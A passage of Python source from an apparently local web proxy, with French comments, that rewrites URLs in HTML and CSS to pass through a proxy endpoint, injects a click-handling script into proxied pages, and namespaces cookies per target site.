        abs_url = urllib.parse.urljoin(base_url, v)
        return f"url({quote}{_proxy_wrap(abs_url, proxy_base)}{quote})"

    out = _PROXY_FORM_TAG_RE.sub(_fix_form_tag, html_text)
    out = _PROXY_ATTR_RE.sub(_rewrite_attr, out)
    out = _PROXY_SRCSET_RE.sub(_rewrite_srcset, out)
    out = _PROXY_CSSURL_RE.sub(_rewrite_cssurl, out)

    if re.search(r"</body\s*>", out, re.I):
        out = re.sub(r"</body\s*>", _PROXY_CLICK_SCRIPT + "</body>", out, count=1, flags=re.I)
    else:
        out += _PROXY_CLICK_SCRIPT
    return out


def rewrite_css_urls_for_proxy(css_text: str, base_url: str, proxy_base: str = "/api/web/proxy") -> str:
    def _rewrite_cssurl(m: re.Match) -> str:
        quote, value = m.group(1), m.group(2)
        v = value.strip()
        if not v or v.startswith("data:"):
            return m.group(0)
        abs_url = urllib.parse.urljoin(base_url, v)
        return f"url({quote}{_proxy_wrap(abs_url, proxy_base)}{quote})"
    return _PROXY_CSSURL_RE.sub(_rewrite_cssurl, css_text)


def rewrite_set_cookie_for_proxy(raw_value: str, namespace: str) -> str:
    """Namespace le nom du cookie (évite les collisions entre cibles), et
    enlève Domain/Secure (le navigateur rejetterait un cookie Secure reçu sur
    notre propre page en http:// local), remet Path=/ pour qu'il ressorte
    sur tout appel au proxy quel que soit le chemin réel de la cible."""
    parts = raw_value.split(";")
    name_value = parts[0].strip()
    if "=" not in name_value:
        return raw_value
    name, value = name_value.split("=", 1)
    new_parts = [f"{namespace}{name.strip()}={value.strip()}"]
    has_path = False
    for p in parts[1:]:
        p_stripped = p.strip()
        low = p_stripped.lower()
        if low.startswith("domain=") or low == "secure" or low.startswith("samesite"):
            continue
        if low.startswith("path="):
            has_path = True
            new_parts.append("Path=/")
            continue
        new_parts.append(p_stripped)
    if not has_path:
        new_parts.append("Path=/")
    new_parts.append("SameSite=Lax")
    return "; ".join(new_parts)


def unnamespace_cookie_header(cookie_header: str, namespace: str) -> str | None:
    """Reconstruit le Cookie: à envoyer à la cible à partir de ceux, namespacés,
    que le navigateur renvoie sur l'URL du proxy -- ne garde que ceux de CETTE
    cible (préfixe) et retire le préfixe pour redonner le nom d'origine."""
    parts = []
    for item in cookie_header.split(";"):
        item = item.strip()
        if not item or "=" not in item:
            continue
        k, v = item.split("=", 1)
        if k.startswith(namespace):
            parts.append(f"{k[len(namespace):]}={v}")
    return "; ".join(parts) if parts else None
